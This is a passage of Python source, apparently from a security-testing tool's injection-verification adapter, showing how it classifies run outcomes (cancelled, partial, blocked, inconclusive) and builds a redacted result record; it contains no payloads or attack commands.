                # No class could mutate the request: nothing was tested, as before.
                raise InjectionVerifyError(next(iter(inapplicable.values())))
        except InjectionVerifyError as exc:
            reason = str(exc)
            timed_out = reason == "deadline"
            status = (
                "cancelled" if reason == "cancelled"
                else "partial" if timed_out or completed else "blocked"
            )
            return CapabilityAdapterResult(
                status=status, observations=tuple(observations), errors=(reason,),
                execution_started=bool(attempted), timed_out=timed_out,
                actual_budget=self._spent(started, attempted),
                partial=bool(attempted) or timed_out,
                parser_version=INJECTION_VERIFY_PARSER_VERSION,
            )

        verified = [item for item in observations if item.get("proof_state") == "verified"]
        errors = tuple(item.error_code for item in results if item.error_code)
        if refused is not None:
            # The target refused the unchanged request: no probe was compared with an answer.
            observations.append(self._observation(
                self.classes[0] if self.classes else "template_injection",
                finding_verdict="inconclusive", inconclusive_reason=refused[1],
                control_status=baseline.status_code,
            ))
            errors = (refusal_error(*refused), *errors)
        applicable = [
            name for name in self.classes if name != "xxe" or _is_xml(self.request)
        ]
        classes_exhausted = (
            refused is None and not errors
            and len(completed) + len(inapplicable) < len(applicable)
        )
        return CapabilityAdapterResult(
            status="partial" if errors or classes_exhausted else "success",
            observations=tuple(observations), errors=errors,
            actual_budget=self._spent(started, attempted),
            partial=bool(errors or classes_exhausted),
            timed_out=any(item.timed_out for item in results),
            execution_started=True, parser_version=INJECTION_VERIFY_PARSER_VERSION,
            redacted_execution={
                "candidate_id": self.candidate.get("candidate_id"),
                "request_ref_id": self.candidate.get("request_ref_id"),
                "method": self.request.method, "field_path": self.field,
                "classes": completed,
                **({"inapplicable_classes": sorted(inapplicable)} if inapplicable else {}),
                "proof_contract": verified[0].get("proof_contract") if verified else None,
                "secret_values_visible": False,
            },
        )


__all__ = [
    "INJECTION_CLASSES", "INJECTION_VERIFY_PARSER_VERSION", "InjectionVerifyAdapter",
    "InjectionVerifyError", "MINIMUM_REQUESTS", "PROOF_CONTRACTS",
]
